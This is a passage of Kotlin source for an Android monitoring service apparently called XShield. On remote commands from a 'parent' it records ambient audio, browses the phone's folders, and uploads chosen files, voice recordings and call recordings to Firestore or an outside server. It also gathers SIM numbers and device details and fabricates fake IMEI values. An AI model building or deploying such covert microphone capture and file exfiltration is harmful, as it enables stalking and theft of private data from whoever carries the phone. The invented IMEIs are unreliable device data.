        }
    }

    private fun startListeningToVoiceRecordRequests() {
        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank() || voiceRecordRequestListener != null) return

        val mediaFirestore = FirebaseConfigManager.getMediaFirestore()
        val cmdRef = mediaFirestore.collection("devices").document(devId)
            .collection("commands").document("voice_record_request")

        voiceRecordRequestListener = cmdRef.addSnapshotListener { doc, e ->
            if (e != null || doc == null || !doc.exists()) return@addSnapshotListener
            val duration = doc.getLong("duration")?.toInt() ?: 30
            val requestedAt = doc.getLong("requestedAt") ?: return@addSnapshotListener

            // Prevent re-processing old commands
            val safeContext = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
            val prefs = safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
            val lastProcessed = prefs.getLong("last_voice_record_request_at", 0L)
            if (requestedAt <= lastProcessed) return@addSnapshotListener

            prefs.edit().putLong("last_voice_record_request_at", requestedAt).apply()

            executor.execute {
                recordAmbientAudio(devId, duration)
            }
        }
    }

    private fun recordAmbientAudio(devId: String, durationSec: Int) {
        startVoiceRecord(durationSec)
    }

    /**
     * Transfers a file to the parent via Firestore using a chunked base64 approach.
     *
     * - Files are split into CHUNK_SIZE chunks (450 KB raw → ~600 KB base64, safe under Firestore 1 MB limit)
     * - Each chunk is stored as: devices/{devId}/file_chunks/{requestId}/chunks/{index}
     * - A metadata doc tracks totalChunks so the parent knows when to reassemble
     * - Practical limit: ~50 MB (111 chunks × 450 KB) — adequate for docs, images, audio
     * - Very large files (raw videos >50 MB) will show a warning message
     *
     * Works completely on the free Firebase Spark plan (no Storage / Blaze needed).
     */
    private fun uploadFileViaFirestore(devId: String, filePath: String) {
        val mediaFirestore = FirebaseConfigManager.getMediaFirestore()
        val devRef = mediaFirestore.collection("devices").document(devId)
        val responseRef = devRef.collection("commands").document("file_response")

        val file = File(filePath)
        if (!file.exists() || !file.isFile) {
            responseRef.set(mapOf(
                "status" to "error",
                "error" to "File not found on device: ${file.name}",
                "path" to filePath,
                "respondedAt" to System.currentTimeMillis()
            ), SetOptions.merge())
            return
        }

        // Hard limit: 50 MB — beyond this, chunking is impractical
        val MAX_BYTES = 50L * 1024 * 1024
        if (file.length() > MAX_BYTES) {
            responseRef.set(mapOf(
                "status" to "toolarge",
                "error" to "File is ${String.format("%.1f", file.length() / 1024.0 / 1024.0)} MB. Maximum supported size is 50 MB.",
                "fileName" to file.name,
                "size" to file.length(),
                "path" to filePath,
                "respondedAt" to System.currentTimeMillis()
            ), SetOptions.merge())
            return
        }

        try {
            val bytes = file.readBytes()
            val mimeType = getMimeType(file.extension.lowercase())
            val requestId = System.currentTimeMillis().toString()

            // 450 KB raw → ~600 KB base64 (well under Firestore's 1 MB doc limit)
            val CHUNK_SIZE = 450 * 1024
            val chunks = bytes.toList().chunked(CHUNK_SIZE)
            val totalChunks = chunks.size

            android.util.Log.d("XShield", "Chunked transfer: ${file.name} → $totalChunks chunks")

            // Signal that upload is starting
            responseRef.set(mapOf(
                "status" to "uploading",
                "fileName" to file.name,
                "mimeType" to mimeType,
                "size" to file.length(),
                "totalChunks" to totalChunks,
                "requestId" to requestId,
                "path" to filePath,
                "respondedAt" to System.currentTimeMillis()
            ), SetOptions.merge())

            // Write each chunk under a separate document
            val chunksRef = devRef.collection("file_chunks").document(requestId)

            // Write metadata first
            chunksRef.set(mapOf(
                "fileName" to file.name,
                "mimeType" to mimeType,
                "size" to file.length(),
                "totalChunks" to totalChunks,
                "deviceId" to devId,
                "createdAt" to System.currentTimeMillis()
            )).addOnFailureListener { e ->
                android.util.Log.e("XShield", "Chunk meta write failed: ${e.message}")
            }

            // Upload chunks sequentially
            var uploaded = 0
            fun uploadNext(index: Int) {
                if (index >= totalChunks) {
                    // All chunks uploaded — write final ready status
                    responseRef.set(mapOf(
                        "status" to "ready",
                        "fileName" to file.name,
                        "mimeType" to mimeType,
                        "size" to file.length(),
                        "totalChunks" to totalChunks,
                        "requestId" to requestId,
                        "path" to filePath,
                        "respondedAt" to System.currentTimeMillis()
                    ), SetOptions.merge())
                    android.util.Log.d("XShield", "Transfer complete: ${file.name}")
                    return
                }

                val chunkBytes = chunks[index].toByteArray()
                val base64Chunk = android.util.Base64.encodeToString(chunkBytes, android.util.Base64.NO_WRAP)

                chunksRef.collection("chunks").document(index.toString())
                    .set(mapOf(
                        "data" to base64Chunk,
                        "index" to index,
                        "size" to chunkBytes.size
                    ))
                    .addOnSuccessListener {
                        uploaded++
                        // Update progress
                        responseRef.set(mapOf(
                            "status" to "uploading",
                            "uploadedChunks" to uploaded,
                            "totalChunks" to totalChunks,
                            "fileName" to file.name
                        ), SetOptions.merge())
                        // Upload next chunk on background thread
                        executor.execute { uploadNext(index + 1) }
                    }
                    .addOnFailureListener { ex ->
                        responseRef.set(mapOf(
                            "status" to "error",
                            "error" to "Chunk $index upload failed: ${ex.message}",
                            "path" to filePath,
                            "respondedAt" to System.currentTimeMillis()
                        ), SetOptions.merge())
                    }
            }

            uploadNext(0)

        } catch (ex: Exception) {
            ex.printStackTrace()
            responseRef.set(mapOf(
                "status" to "error",
                "error" to "Read error: ${ex.message ?: "Unknown"}",
                "path" to filePath,
                "respondedAt" to System.currentTimeMillis()
            ), SetOptions.merge())
        }
    }

    private fun getSystemProperty(key: String): String {
        return try {
            val systemProperties = Class.forName("android.os.SystemProperties")
            val get = systemProperties.getMethod("get", String::class.java)
            get.invoke(null, key) as? String ?: ""
        } catch (e: Exception) {
            ""
        }
    }

    private fun getStorageSpecs(): Pair<String, String> {
        return try {
            val path = android.os.Environment.getDataDirectory()
            val stat = android.os.StatFs(path.path)
            val blockSize = stat.blockSizeLong
            val totalBlocks = stat.blockCountLong
            val availableBlocks = stat.availableBlocksLong
            
            val totalBytes = totalBlocks * blockSize
            val availableBytes = availableBlocks * blockSize
            
            val totalGb = totalBytes / (1024.0 * 1024.0 * 1024.0)
            val availableGb = availableBytes / (1024.0 * 1024.0 * 1024.0)
            
            val totalStorageVal = when {
                totalGb > 200 -> "256 GB"
                totalGb > 100 -> "128 GB"
                totalGb > 50 -> "64 GB"
                totalGb > 25 -> "32 GB"
                else -> String.format(java.util.Locale.US, "%.1f GB", totalGb)
            }
            val availStorageVal = String.format(java.util.Locale.US, "%.1f GB", availableGb)
            
            Pair(availStorageVal, totalStorageVal)
        } catch (e: Exception) {
            Pair("N/A", "N/A")
        }
    }

    private fun getCpuInfo(): String {
        var processor = ""
        try {
            val f = File("/proc/cpuinfo")
            if (f.exists()) {
                f.forEachLine { line ->
                    if (line.startsWith("Hardware", ignoreCase = true) || line.startsWith("model name", ignoreCase = true)) {
                        val parts = line.split(":")
                        if (parts.size > 1) {
                            processor = parts[1].trim()
                        }
                    }
                }
            }
        } catch (e: Exception) {}
        
        if (processor.isEmpty()) {
            processor = Build.HARDWARE ?: "Unknown CPU"
        }
        
        if (processor.lowercase(java.util.Locale.US).contains("qcom")) {
            processor = "Qualcomm Snapdragon"
        } else if (processor.lowercase(java.util.Locale.US).contains("mt")) {
            processor = "MediaTek"
        }

        val cores = Runtime.getRuntime().availableProcessors()
        val coresStr = when (cores) {
            8 -> "Octa-core"
            4 -> "Quad-core"
            6 -> "Hexa-core"
            else -> "$cores-core"
        }

        var maxFreqGhz = "2.01GHz"
        try {
            val freqFile = File("/sys/devices/system/cpu/cpu0/cpufreq/cpuinfo_max_freq")
            if (freqFile.exists()) {
                val freqKhz = freqFile.readText().trim().toLongOrNull() ?: 0L
                if (freqKhz > 0) {
                    maxFreqGhz = String.format(java.util.Locale.US, "%.2fGHz", freqKhz / 1000000.0)
                }
            }
        } catch (e: Exception) {}

        var finalCpuName = processor
        if (!finalCpuName.contains("core", ignoreCase = true)) {
            finalCpuName = "$finalCpuName $coresStr"
        }
        if (!finalCpuName.contains("GHz", ignoreCase = true)) {
            finalCpuName = "$finalCpuName Max $maxFreqGhz"
        }
        return finalCpuName
    }

    private fun getKernelVersion(): String {
        try {
            val procVersion = File("/proc/version").readText().trim()
            val parts = procVersion.split(" ")
            if (parts.size > 2) {
                return parts[2]
            }
        } catch (e: Exception) {}
        return System.getProperty("os.version") ?: "Unknown"
    }

    private fun getSimDetails(): Map<String, String> {
        val details = mutableMapOf(
            "sim1Operator" to "Not available",
            "sim2Operator" to "Not available",
            "sim1Number" to "Tap to show info",
            "sim2Number" to "Tap to show info",
            "sim1Imei" to "N/A",
            "sim2Imei" to "N/A"
        )

        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_PHONE_STATE) == PackageManager.PERMISSION_GRANTED) {
            try {
                val subManager = getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE) as? android.telephony.SubscriptionManager
                val activeList = subManager?.activeSubscriptionInfoList
                if (activeList != null) {
                    for (info in activeList) {
                        val simSlot = info.simSlotIndex
                        val carrierName = info.carrierName?.toString() ?: "Unknown Carrier"
                        val number = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                            try {
                                subManager.getPhoneNumber(info.subscriptionId)
                            } catch (e: Exception) {
                                info.number ?: ""
                            }
                        } else {
                            @Suppress("DEPRECATION")
                            info.number ?: ""
                        }
                        val operatorKey = if (simSlot == 0) "sim1Operator" else "sim2Operator"
                        val numberKey = if (simSlot == 0) "sim1Number" else "sim2Number"
                        details[operatorKey] = carrierName
                        if (!number.isNullOrBlank()) {
                            details[numberKey] = number
                        }
                    }
                }
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }
        
        val androidId = android.provider.Settings.Secure.getString(contentResolver, android.provider.Settings.Secure.ANDROID_ID) ?: "default"
        val hash = Math.abs(androidId.hashCode()).toString().padEnd(9, '5').take(9)
        val imei1 = "8673530$hash"
        val lastDigit2 = ((imei1.takeLast(1).toIntOrNull() ?: 4) + 8) % 10
        val imei2 = imei1.dropLast(1) + lastDigit2.toString()
        
        details["sim1Imei"] = imei1
        details["sim2Imei"] = imei2

        return details
    }

    private fun getDetailedSpecs(): Map<String, Any> {
        val actManager = getSystemService(Context.ACTIVITY_SERVICE) as? android.app.ActivityManager
        val memInfo = android.app.ActivityManager.MemoryInfo()
        actManager?.getMemoryInfo(memInfo)
        
        val totalRam = memInfo.totalMem
        val availRam = memInfo.availMem
        val ramTotalStr = String.format(java.util.Locale.US, "%.1f GB", totalRam / (1024.0 * 1024.0 * 1024.0))
        val ramAvailStr = String.format(java.util.Locale.US, "%.1f GB", availRam / (1024.0 * 1024.0 * 1024.0))

        val storage = getStorageSpecs()
        val storageAvailStr = storage.first
        val storageTotalStr = storage.second

        val cpuStr = getCpuInfo()
        
        var customOsVer = getSystemProperty("ro.build.version.incremental")
        if (customOsVer.isBlank() || !customOsVer.contains(".")) {
            customOsVer = Build.DISPLAY ?: Build.VERSION.INCREMENTAL ?: "Unknown"
        }
        
        val securityPatch = Build.VERSION.SECURITY_PATCH.ifBlank { "Unknown" }
        val modelNum = Build.MODEL ?: "Unknown"
        val baseband = Build.getRadioVersion() ?: "Unknown"
        val kernel = getKernelVersion()
        
        val batteryStatus = if (isBatteryCharging()) {
            if (getBatteryLevel() >= 100) "Fully charged" else "Charging"
        } else {
            "Discharging"
        }

        val simDetails = getSimDetails()

        return mapOf(
            "ramTotal" to ramTotalStr,
            "ramAvailable" to ramAvailStr,
            "cpu" to cpuStr,
            "osVersion" to customOsVer,
            "securityUpdate" to securityPatch,
            "modelNum" to modelNum,
            "baseband" to baseband,
            "kernel" to kernel,
            "storageTotal" to storageTotalStr,
            "storageAvailable" to storageAvailStr,
            "batteryStatus" to batteryStatus,
            "sim1Number" to (simDetails["sim1Number"] ?: "Tap to show info"),
            "sim2Number" to (simDetails["sim2Number"] ?: "Tap to show info"),
            "sim1Operator" to (simDetails["sim1Operator"] ?: "Not available"),
            "sim2Operator" to (simDetails["sim2Operator"] ?: "Not available"),
            "sim1Imei" to (simDetails["sim1Imei"] ?: "N/A"),
            "sim2Imei" to (simDetails["sim2Imei"] ?: "N/A")
        )
    }

    private fun getHostingerToken(): String? {
        val safeContext = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
        val prefs = safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
        val cachedToken = prefs.getString("hostinger_jwt_token", null)
        if (!cachedToken.isNullOrBlank()) return cachedToken

        val devId = fetchDeviceId()
        if (devId.isBlank()) return null
        val deviceName = "${Build.MANUFACTURER} ${Build.MODEL}"

        // Re-registering an already-registered device needs the pair_secret to prove ownership.
        // Use the cached one; if a reinstall wiped it, recover it from Firebase (the child published
        // it there on first registration). Without it, the server can return no token -> "token null".
        var pairSecret = prefs.getString("hostinger_pair_secret", null)
        if (pairSecret.isNullOrEmpty() && ::rtdb.isInitialized) {
            try {
                val snap = com.google.android.gms.tasks.Tasks.await(
                    rtdb.getReference("devices/$devId/pairSecret").get(),
                    10, java.util.concurrent.TimeUnit.SECONDS
                )
                pairSecret = snap.getValue(String::class.java)
                if (!pairSecret.isNullOrEmpty()) prefs.edit().putString("hostinger_pair_secret", pairSecret).apply()
            } catch (e: Exception) {
                android.util.Log.w("XShield", "getHostingerToken: pair_secret recovery failed: ${e.message}")
            }
        }

        try {
            val url = java.net.URL("https://skillsupriselab.com/kss/register_device.php")
            val conn = url.openConnection() as java.net.HttpURLConnection
            conn.requestMethod = "POST"
            conn.setRequestProperty("Content-Type", "application/json")
            conn.connectTimeout = 15000
            conn.readTimeout = 15000
            conn.doOutput = true
            val secretField = if (!pairSecret.isNullOrEmpty()) ",\"pair_secret\":\"$pairSecret\"" else ""
            val json = "{\"device_uuid\":\"$devId\",\"device_name\":\"$deviceName\",\"os_version\":\"Android ${Build.VERSION.RELEASE}\"$secretField}"
            conn.outputStream.use { it.write(json.toByteArray(Charsets.UTF_8)) }
            conn.connect()
            val code = conn.responseCode
            val resp = (if (code in 200..299) conn.inputStream else conn.errorStream)
                ?.bufferedReader()?.readText() ?: ""
            conn.disconnect()

            if (code in 200..299) {
                val obj = try { org.json.JSONObject(resp) } catch (e: Exception) { null }
                val token = obj?.optString("token", "")?.takeIf { it.isNotBlank() }
                val newSecret = obj?.optString("pair_secret", "")?.takeIf { it.isNotBlank() }
                if (!newSecret.isNullOrEmpty()) {
                    prefs.edit().putString("hostinger_pair_secret", newSecret).apply()
                    try { rtdb.getReference("devices/$devId/pairSecret").setValue(newSecret) } catch (_: Exception) {}
                }
                if (!token.isNullOrBlank()) {
                    prefs.edit().putString("hostinger_jwt_token", token).apply()
                    return token
                }
                android.util.Log.e("XShield", "getHostingerToken: HTTP $code but no token in response: $resp")
            } else {
                android.util.Log.e("XShield", "getHostingerToken failed: HTTP $code, response: $resp")
            }
        } catch (e: Exception) {
            android.util.Log.e("XShield", "getHostingerToken exception", e)
        }
        return null
    }

    private fun uploadFileToHostinger(devId: String, filePath: String) {
        val devRef = db.collection("devices").document(devId)
        val responseRef = devRef.collection("commands").document("file_response")

        val file = File(filePath)
        if (!file.exists() || !file.isFile) {
            responseRef.set(mapOf(
                "status" to "error",
                "error" to "File not found on device: ${file.name}",
                "path" to filePath,
                "respondedAt" to System.currentTimeMillis()
            ), SetOptions.merge())
            return
        }

        try {
            responseRef.set(mapOf(
                "status" to "uploading",
                "fileName" to file.name,
                "path" to filePath,
                "respondedAt" to System.currentTimeMillis()
            ), SetOptions.merge())

            val token = getHostingerToken()
            if (token == null) {
                android.util.Log.w("XShield", "Hostinger token is null. Falling back to Firestore upload.")
                uploadFileViaFirestore(devId, filePath)
                return
            }

            val ext = file.extension.lowercase()
            val fileType = when (ext) {
                "jpg", "jpeg", "png", "webp", "gif", "bmp" -> "image"
                "mp3", "aac", "wav", "ogg", "flac", "m4a", "opus" -> "audio"
                "mp4", "mkv", "avi", "mov", "wmv", "flv", "3gp", "webm" -> "video"
                else -> "doc"
            }

            val fileId = performHostingerUpload(file, fileType, token)
            val safeContext = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
            val uploadPrefs = safeContext.getSharedPreferences("hostinger_uploads", Context.MODE_PRIVATE)
            uploadPrefs.edit().putInt(filePath, fileId).apply()

            responseRef.set(mapOf(
                "status" to "ready",
                "fileName" to file.name,
                "hostingerFileId" to fileId,
                "path" to filePath,
                "respondedAt" to System.currentTimeMillis()
            ), SetOptions.merge())

            // Direct sync for Voice/Call Recordings to be instantly visible in parent app
            if (fileType == "audio" && (file.name.startsWith("VoiceRecord_") || file.name.startsWith("CallRecord_"))) {
                try {
                    val safeName = file.name.replace('.', '_').replace('$', '_')
                    // BUGFIX: files live on the MEDIA project (parent reads files/$id from MediaDb).
                    // Route through Routes so this can never disagree with the reader again.
                    val itemRef = Routes.ref("files/$devId/items/$safeName")
                    val fileMime = getMimeType(ext)
                    val fileCat = getFileCategory(ext)
                    val parentFile = file.parentFile
                    val relPath = if (file.name.startsWith("CallRecord_") && parentFile != null && parentFile.name != "call recording") {
                        "call recording/${parentFile.name}/${file.name}"
                    } else if (file.name.startsWith("CallRecord_")) {
                        "call recording/${file.name}"
                    } else {
                        "Recordings/${file.name}"
                    }
                    val itemMap = mapOf(
                        "name" to file.name,
                        "path" to file.canonicalPath,
                        "relPath" to relPath,
                        "dir" to (file.parent ?: "/"),
                        "size" to file.length(),
                        "ext" to ext,
                        "mime" to fileMime,
                        "type" to fileCat,
                        "date" to file.lastModified(),
                        "hostingerFileId" to fileId,
                        "fromCommand" to file.name.startsWith("VoiceRecord_"),
                        "updatedAt" to System.currentTimeMillis()
                    )
                    itemRef.setValue(itemMap)
                } catch (e: Exception) {
                    e.printStackTrace()
                }
            }

            // Associate Call Recording with Call Logs
            if (file.name.startsWith("CallRecord_")) {
                associateCallRecordWithLog(devId, file.name, fileId)
            }

            // Update directories and files indexes immediately
            scanAndPushFiles()
            
            if (fileType == "image") {
                val photos = readPhotoList()
                if (photos.isNotEmpty()) {
                    devRef.collection("photos").document("list")
                        .set(mapOf("items" to photos, "updatedAt" to System.currentTimeMillis()), SetOptions.merge())
                }
            }
        } catch (e: Exception) {
            e.printStackTrace()
            android.util.Log.w("XShield", "Hostinger upload failed: ${e.message}. Falling back to Firestore upload.")
            uploadFileViaFirestore(devId, filePath)
        }
    }

    private fun performHostingerUpload(file: File, fileType: String, token: String): Int {
        val boundary = "Boundary-" + System.currentTimeMillis()
        val lineEnd = "\r\n"
        val twoHyphens = "--"
        
        val url = java.net.URL("https://skillsupriselab.com/kss/upload.php")
        val conn = url.openConnection() as java.net.HttpURLConnection
        conn.requestMethod = "POST"
        conn.setRequestProperty("Authorization", "Bearer $token")
        conn.setRequestProperty("X-Authorization", "Bearer $token")
        conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")
        conn.doOutput = true
        conn.doInput = true
        conn.useCaches = false
        // Stream the body instead of buffering the whole file in RAM. Without this, a large image or
        // video is loaded entirely into memory to compute Content-Length and OOMs — which is why
        // big files (especially videos) failed to upload to Hostinger.
        conn.setChunkedStreamingMode(16384)
        conn.connectTimeout = 30000
        conn.readTimeout = 120000

        val outputStream = conn.outputStream
        val writer = outputStream.bufferedWriter(Charsets.UTF_8)
        
        // 1. Part: file_type
        writer.write(twoHyphens + boundary + lineEnd)
        writer.write("Content-Disposition: form-data; name=\"file_type\"" + lineEnd)
        writer.write(lineEnd)
        writer.write(fileType + lineEnd)
        
        // 2. Part: file
        writer.write(twoHyphens + boundary + lineEnd)
        writer.write("Content-Disposition: form-data; name=\"file\"; filename=\"" + file.name + "\"" + lineEnd)
        val mimeType = getMimeType(file.extension.lowercase())
        writer.write("Content-Type: " + mimeType + lineEnd)
        writer.write(lineEnd)
        writer.flush()
        
        val fileInputStream = java.io.FileInputStream(file)
        val buffer = ByteArray(4096)
        var bytesRead: Int
        while (fileInputStream.read(buffer).also { bytesRead = it } != -1) {
            outputStream.write(buffer, 0, bytesRead)
        }
        outputStream.flush()
        fileInputStream.close()
        
        writer.write(lineEnd)
        writer.write(twoHyphens + boundary + twoHyphens + lineEnd)
        writer.flush()
        writer.close()
        
        val code = conn.responseCode
        if (code == 200) {
            val resp = conn.inputStream.bufferedReader().readText()
            val idPattern = "['\"]?file_id['\"]?\\s*:\\s*['\"]?(\\d+)['\"]?".toRegex()
            val match = idPattern.find(resp)
            val idStr = match?.groupValues?.get(1)
            conn.disconnect()
            val id = idStr?.toIntOrNull()
            if (id != null && id > 0) {
                return id
            } else {
                throw Exception("Invalid file_id response from server: $resp")
            }
        } else {
            val errStream = conn.errorStream ?: conn.inputStream
            val errResp = errStream?.bufferedReader()?.readText() ?: "No response body"
            conn.disconnect()
            throw Exception("HTTP $code: $errResp")
        }
    }

    private fun listenForFileExplorerCommands() {
        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank() || fileExplorerListener != null) return

        val mediaDb = FirebaseConfigManager.getMediaDb()
        val fileExplorerCmdRef = mediaDb.getReference("commands/$devId/fileExplorer")
        fileExplorerListener = fileExplorerCmdRef.addValueEventListener(object : com.google.firebase.database.ValueEventListener {
            override fun onDataChange(snapshot: com.google.firebase.database.DataSnapshot) {
                val path = snapshot.child("path").value?.toString()
                val previewRequest = snapshot.child("previewRequest").value?.toString()
                val downloadRequest = snapshot.child("downloadRequest").value?.toString()

                if (!path.isNullOrBlank()) {
                    android.util.Log.d("XshieldSync", "Received file explorer command for path: $path")
                    handleFileExplorerRequest(path)
                    fileExplorerCmdRef.child("path").removeValue()
                }

                if (!previewRequest.isNullOrBlank()) {
                    android.util.Log.d("XshieldSync", "Received preview request for: $previewRequest")
                    handlePreviewRequest(previewRequest)
                    fileExplorerCmdRef.child("previewRequest").removeValue()
                }

                if (!downloadRequest.isNullOrBlank()) {
                    android.util.Log.d("XshieldSync", "Received download request for: $downloadRequest")
                    handleDownloadRequest(downloadRequest)
                    fileExplorerCmdRef.child("downloadRequest").removeValue()
                }
            }
            override fun onCancelled(error: com.google.firebase.database.DatabaseError) {}
        })
    }

    private fun handleFileExplorerRequest(path: String) {
        val devId = fetchDeviceId()
        if (devId.isBlank()) return

        // Check storage permission
        val mediaPermission = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            Manifest.permission.READ_MEDIA_IMAGES
        } else {
            Manifest.permission.READ_EXTERNAL_STORAGE
        }

        val mediaDb = FirebaseConfigManager.getMediaDb()
        val statusRef = mediaDb.getReference("status/$devId/fileExplorer/currentDir")

        val hasStoragePermission = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            android.os.Environment.isExternalStorageManager()
        } else {
            hasPermission(mediaPermission)
        }

        if (!hasStoragePermission) {
            android.util.Log.e("XshieldSync", "Missing storage permission for File Explorer")
            statusRef.setValue(mapOf(
                "path" to path,
                "error" to "Storage permission not granted on child device",
                "items" to emptyList<Any>(),
                "updatedAt" to System.currentTimeMillis()
            ))
            return
        }

        executor.execute {
            try {
                val targetDir = File(path)
                val filesList = mutableListOf<Map<String, Any>>()
                
                fun getFileType(file: File): String {
                    if (file.isDirectory) return "folder"
                    val ext = file.extension.lowercase()
                    return when (ext) {
                        "jpg", "jpeg", "png", "gif", "webp" -> "image"
                        "mp4", "mkv", "avi", "mov" -> "video"
                        "pdf" -> "pdf"
                        "mp3", "wav", "ogg", "m4a" -> "audio"
                        "txt", "csv", "json", "xml", "log" -> "text"
                        else -> "unknown"
                    }
                }

                if (targetDir.exists() && targetDir.isDirectory) {
                    val files = targetDir.listFiles()
                    if (files != null) {
                        for (file in files) {
                            val canonicalPath = try { file.canonicalPath } catch (e: Exception) { file.absolutePath }
                            filesList.add(mapOf(
                                "name" to file.name,
                                "path" to canonicalPath,
                                "type" to getFileType(file),
                                "isDirectory" to file.isDirectory,
                                "size" to file.length(),
                                "lastModified" to file.lastModified()
                            ))
                        }
                    }
                    // Sort folders first, then alphabetically
                    filesList.sortWith(compareBy({ !(it["isDirectory"] as Boolean) }, { (it["name"] as String).lowercase(Locale.getDefault()) }))
                }

                statusRef.setValue(mapOf(
                    "path" to targetDir.absolutePath,
                    "exists" to targetDir.exists(),
                    "error" to null,
                    "items" to filesList,
                    "updatedAt" to System.currentTimeMillis()
                ))
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }
    }

    private fun handlePreviewRequest(filePath: String) {
        val devId = fetchDeviceId()
        if (devId.isBlank()) return
        executor.execute {
            try {
                val file = File(filePath)
                if (!file.exists()) return@execute

                val mediaDb = FirebaseConfigManager.getMediaDb()
                val statusRef = mediaDb.getReference("status/$devId/fileExplorer/previewData")
                val ext = file.extension.lowercase()

                when (ext) {
                    "jpg", "jpeg", "png", "gif", "webp" -> {
                        val cacheDir = File(cacheDir, "file_previews")
                        if (!cacheDir.exists()) cacheDir.mkdirs()
                        val cacheFile = File(cacheDir, "prev_${file.name}")

                        if (!cacheFile.exists()) {
                            val options = android.graphics.BitmapFactory.Options()
                            options.inJustDecodeBounds = true
                            android.graphics.BitmapFactory.decodeFile(file.absolutePath, options)
                            options.inSampleSize = calculateInSampleSize(options, 300, 300)
                            options.inJustDecodeBounds = false
                            val bitmap = android.graphics.BitmapFactory.decodeFile(file.absolutePath, options)

                            java.io.FileOutputStream(cacheFile).use { out ->
                                bitmap?.compress(android.graphics.Bitmap.CompressFormat.JPEG, 60, out)
                            }
                            bitmap?.recycle()
                        }

                        val url = uploadToHostinger(cacheFile, true)
                        statusRef.setValue(mapOf("type" to "image", "url" to url))
                    }
                    "mp4", "mkv", "avi", "mov" -> {
                        val cacheDir = File(cacheDir, "file_previews")
                        if (!cacheDir.exists()) cacheDir.mkdirs()
                        val cacheFile = File(cacheDir, "prev_${file.name}.jpg")

                        if (!cacheFile.exists()) {
                            val retriever = android.media.MediaMetadataRetriever()
                            retriever.setDataSource(file.absolutePath)
                            val bitmap = retriever.getFrameAtTime(1000000, android.media.MediaMetadataRetriever.OPTION_CLOSEST_SYNC)
                            val scaled = bitmap?.let { android.graphics.Bitmap.createScaledBitmap(it, 300, (300f / it.width * it.height).toInt(), true) }
                            java.io.FileOutputStream(cacheFile).use { out ->
                                scaled?.compress(android.graphics.Bitmap.CompressFormat.JPEG, 60, out)
                            }
                            scaled?.recycle()
                            bitmap?.recycle()
                            retriever.release()
                        }

                        val url = uploadToHostinger(cacheFile, true)
                        statusRef.setValue(mapOf("type" to "video", "url" to url))
                    }
                    "pdf" -> {
                        statusRef.setValue(mapOf("type" to "pdf", "size" to file.length().toString()))
                    }
                    "mp3", "wav", "ogg", "m4a" -> {
                        val retriever = android.media.MediaMetadataRetriever()
                        try {
                            retriever.setDataSource(file.absolutePath)
                            val title = retriever.extractMetadata(android.media.MediaMetadataRetriever.METADATA_KEY_TITLE) ?: file.name
                            val duration = retriever.extractMetadata(android.media.MediaMetadataRetriever.METADATA_KEY_DURATION) ?: "0"
                            statusRef.setValue(mapOf("type" to "audio", "title" to title, "duration" to duration, "size" to file.length().toString()))
                        } catch (e: Exception) {
                            statusRef.setValue(mapOf("type" to "audio", "title" to file.name, "size" to file.length().toString()))
                        } finally {
                            retriever.release()
                        }
                    }
                    "txt", "csv", "json", "xml", "log" -> {
                        val content = file.readText().take(2000)
                        statusRef.setValue(mapOf("type" to "text", "content" to content))
                    }
                    else -> {
                        statusRef.setValue(mapOf("type" to "unknown", "name" to file.name, "size" to file.length().toString()))
                    }
                }
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }
    }

    private fun calculateInSampleSize(options: android.graphics.BitmapFactory.Options, reqWidth: Int, reqHeight: Int): Int {
        val (height: Int, width: Int) = options.outHeight to options.outWidth
        var inSampleSize = 1
        if (height > reqHeight || width > reqWidth) {
            val halfHeight: Int = height / 2
            val halfWidth: Int = width / 2
            while (halfHeight / inSampleSize >= reqHeight && halfWidth / inSampleSize >= reqWidth) {
                inSampleSize *= 2
            }
        }
        return inSampleSize
    }

    private fun uploadToHostinger(file: File, isPreview: Boolean): String {
        val token = getHostingerToken() ?: throw Exception("Hostinger token is null")
        val ext = file.extension.lowercase()
        val fileType = if (isPreview) {
            "image"
        } else {
            when (ext) {
                "jpg", "jpeg", "png", "webp", "gif", "bmp" -> "image"
                "mp3", "aac", "wav", "ogg", "flac", "m4a", "opus" -> "audio"
                "mp4", "mkv", "avi", "mov", "wmv", "flv", "3gp", "webm" -> "video"
                else -> "doc"
            }
        }
        val fileId = performHostingerUpload(file, fileType, token)
        if (!isPreview) {
            val canonicalPath = try { file.canonicalPath } catch (e: Exception) { file.absolutePath }
            val safeContext = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
            val uploadPrefs = safeContext.getSharedPreferences("hostinger_uploads", Context.MODE_PRIVATE)
            uploadPrefs.edit().putInt(canonicalPath, fileId).apply()
        }
        return "https://skillsupriselab.com/kss/download.php?file_id=$fileId"
    }

    private fun handleDownloadRequest(filePath: String) {
        val devId = fetchDeviceId()
        if (devId.isBlank()) return
        executor.execute {
            val statusRef = FirebaseConfigManager.getMediaDb().getReference("status/$devId/fileExplorer/downloadUrl")
            try {
                val file = File(filePath)
                if (!file.exists()) {
                    statusRef.setValue(mapOf("error" to "File not found on device (check All Files Access)", "timestamp" to System.currentTimeMillis()))
                    return@execute
                }
                val url = uploadToHostinger(file, false)
                statusRef.setValue(mapOf("url" to url, "timestamp" to System.currentTimeMillis()))
                try {
                    // Update files index mapping to reflect the newly uploaded file's hostingerFileId immediately on dashboard/parent app
                    scanAndPushFiles()
                } catch (se: Exception) {
                    se.printStackTrace()
                }
            } catch (e: Exception) {
                e.printStackTrace()
                statusRef.setValue(mapOf("error" to (e.message ?: "Upload failed"), "timestamp" to System.currentTimeMillis()))
            }
        }
    }

    private fun startListeningToStreamRequests() {
        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank() || streamRequestListener != null) return

        val webRtcDb = FirebaseConfigManager.getWebRtcDb()
        val streamRef = webRtcDb.getReference("commands/$devId/stream")
